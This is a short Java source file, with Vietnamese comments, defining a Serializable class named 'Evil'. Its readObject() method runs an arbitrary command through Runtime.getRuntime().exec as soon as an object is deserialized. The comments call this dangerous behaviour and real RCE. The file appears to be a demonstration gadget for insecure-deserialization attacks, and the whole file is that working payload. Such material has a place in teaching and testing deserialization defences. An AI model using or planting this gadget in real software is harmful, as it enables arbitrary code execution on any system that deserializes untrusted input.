import java.io.*;

public class Evil implements Serializable {
    private String cmd;

    public Evil(String cmd) {
        this.cmd = cmd;
    }

    private void readObject(ObjectInputStream in) throws IOException, ClassNotFoundException {
        in.defaultReadObject();

        // hành vi nguy hiểm tại đây
        System.out.println("[Evil] readObject() được kích hoạt!");
        Runtime.getRuntime().exec(cmd);   // RCE thật sự (cục bộ)
    }

    public String toString() {
        return "Evil{cmd='" + cmd + "'}";
    }
}
